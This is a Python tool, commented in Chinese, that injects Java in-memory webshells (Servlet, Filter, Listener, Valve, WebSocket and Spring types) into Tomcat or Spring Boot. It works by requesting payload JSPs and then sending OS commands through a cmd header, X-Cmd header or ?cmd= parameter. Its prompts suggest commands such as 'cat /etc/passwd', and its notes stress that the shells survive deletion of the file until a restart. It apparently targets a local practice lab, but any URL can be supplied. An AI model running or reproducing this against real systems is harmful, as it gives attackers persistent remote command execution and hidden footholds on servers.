#!/usr/bin/env python3
"""
内存马注入辅助脚本（双模式）

【模式一：交互式菜单（不传参数，推荐，不用记命令）】
    python inject.py
    → 弹出菜单，按数字选择内存马类型即可

【模式二：命令行（传参数）】
    python inject.py <type> [--url http://localhost:8888] [--cmd whoami]

type 可选：
    servlet, filter, listener, valve, websocket,
    spring-controller, spring-interceptor

原理：访问对应 payload jsp 触发注入，注入成功后内存马常驻 JVM，
      即便删除 jsp 文件依然存活，直到 Tomcat 重启。
"""
import sys
import urllib.request
import urllib.parse

# ============ 类型定义表（菜单与注入都从这里读，加类型只需改这一处） ============
TYPES = {
    "1": {"name": "servlet",             "cn": "Servlet 型",       "port": "8888", "desc": "注册恶意 Servlet，特定 URL 触发"},
    "2": {"name": "filter",              "cn": "Filter 型",        "port": "8888", "desc": "最常用！拦截所有请求，头 cmd: 或 ?cmd= 触发"},
    "3": {"name": "listener",            "cn": "Listener 型",      "port": "8888", "desc": "监听请求事件，盲打（结果看 docker logs）"},
    "4": {"name": "valve",               "cn": "Valve 型",         "port": "8888", "desc": "Tomcat 责任链更底层，?cmd= 或 X-Cmd 头触发"},
    "5": {"name": "websocket",           "cn": "WebSocket 型",     "port": "8888", "desc": "双向通道，ws://localhost:8888/memshell/memshell-ws"},
    "6": {"name": "spring-controller",   "cn": "Spring Controller", "port": "8889", "desc": "SpringBoot 动态注册路由 /memshell-spring"},
    "7": {"name": "spring-interceptor",  "cn": "Spring 拦截器",    "port": "8889", "desc": "SpringBoot 拦截器，?cmd= 触发"},
}

def get_default_url(port):
    return f"http://localhost:{port}"

def build_paths(name, base):
    """根据类型名和 base url 生成注入路径与触发路径"""
    payload_map = {
        "servlet":            f"{base}/memshell/payloads/servlet.jsp",
        "filter":             f"{base}/memshell/payloads/filter.jsp",
        "listener":           f"{base}/memshell/payloads/listener.jsp",
        "valve":              f"{base}/memshell/payloads/valve.jsp",
        "websocket":          f"{base}/memshell/payloads/websocket.jsp",
        "spring-controller":  f"{base}/memshell/payloads/spring-controller.jsp",
        "spring-interceptor": f"{base}/memshell/payloads/spring-interceptor.jsp",
    }
    trigger_map = {
        "servlet":            f"{base}/memshell/memshell-servlet",
        "filter":             f"{base}/memshell/index.jsp",
        "listener":           f"{base}/memshell/index.jsp",
        "valve":              f"{base}/memshell/index.jsp",
        "websocket":          f"{base}/memshell/index.jsp",
        "spring-controller":  f"{base}/memshell-spring",
        "spring-interceptor": f"{base}/memshell/index.jsp",
    }
    return payload_map[name], trigger_map[name]

def do_inject(name, base, cmd):
    """执行注入并触发验证"""
    inj_url, trig = build_paths(name, base)

    print()
    print("=" * 60)
    print(f"[*] 注入 {name} 内存马")
    print(f"[*] 注入 URL: {inj_url}")
    print("=" * 60)
    try:
        resp = urllib.request.urlopen(inj_url, timeout=10)
        body = resp.read().decode("utf-8", "ignore")
        # 去掉 HTML 标签，方便读结果
        import re
        text = re.sub(r'<[^>]+>', ' ', body)
        text = re.sub(r'\s+', ' ', text).strip()
        print("[注入响应]")
        print("    " + text[:1500])
    except Exception as e:
        print(f"[!] 注入失败: {e}")
        return False

    # 触发验证
    print()
    print(f"[*] 触发验证（命令: {cmd}）")
    if name in ("filter", "listener"):
        print("    提示: Listener 型结果在 docker logs，HTTP 不直接回显")
    try:
        # filter/valve 用 header 触发更干净；其他用参数
        headers = {}
        use_param = name not in ("filter",)
        if name == "filter":
            headers = {"cmd": cmd}
            url = trig
        elif name == "valve":
            headers = {"X-Cmd": cmd}
            url = trig
        else:
            q = urllib.parse.urlencode({"cmd": cmd})
            url = f"{trig}?{q}"
        print(f"[*] 触发 URL: {url}")
        req = urllib.request.Request(url, headers=headers)
        resp = urllib.request.urlopen(req, timeout=10)
        body = resp.read().decode("utf-8", "ignore")
        print("[触发结果]")
        # 命令执行结果一般在 <pre> 里，原样打印更直观
        print(body[:1500])
    except Exception as e:
        print(f"[!] 触发失败: {e}")
    return True

def interactive_mode():
    """交互式菜单模式"""
    print()
    print("=" * 60)
    print("   Java 内存马注入工具 —— 交互式菜单")
    print("=" * 60)
    print()
    print("  请选择要注入的内存马类型（输入数字回车）：")
    print()
    for k in sorted(TYPES.keys(), key=int):
        t = TYPES[k]
        print(f"    [{k}] {t['cn']:<20} 端口{t['port']}  {t['desc']}")
    print()
    print("    [0] 退出")
    print("    [q] 退出")
    print()

    while True:
        choice = input("  >>> 你的选择: ").strip().lower()
        if choice in ("0", "q", "quit", "exit", ""):
            print("  已退出。")
            return
        if choice not in TYPES:
            print(f"  ⚠️ 无效选择 '{choice}'，请输入 1-{len(TYPES)} 的数字，或 0/q 退出")
            continue

        t = TYPES[choice]
        base = get_default_url(t["port"])

        # 询问触发命令
        cmd = input(f"  >>> 触发命令（回车默认 whoami，如 ip addr / cat /etc/passwd）: ").strip()
        if not cmd:
            cmd = "whoami"

        do_inject(t["name"], base, cmd)

        print()
        again = input("  >>> 继续注入其他类型？[y/N]: ").strip().lower()
        if again not in ("y", "yes"):
            print("  已退出。")
            return

def cli_mode(argv):
    """命令行模式（保留原用法）"""
    import argparse
    p = argparse.ArgumentParser(description="Java 内存马注入辅助脚本")
    p.add_argument("type", choices=[t["name"] for t in TYPES.values()])
    p.add_argument("--url", default=None, help="靶场地址，默认按类型选端口")
    p.add_argument("--cmd", default="whoami", help="触发命令")
    args = p.parse_args(argv)

    # 找对应类型拿到默认端口
    port = None
    for t in TYPES.values():
        if t["name"] == args.type:
            port = t["port"]
            break
    base = args.url.rstrip("/") if args.url else get_default_url(port)

    do_inject(args.type, base, args.cmd)

if __name__ == "__main__":
    # 传了参数 → 命令行模式；没传 → 交互式菜单
    if len(sys.argv) > 1:
        cli_mode(sys.argv[1:])
    else:
        interactive_mode()
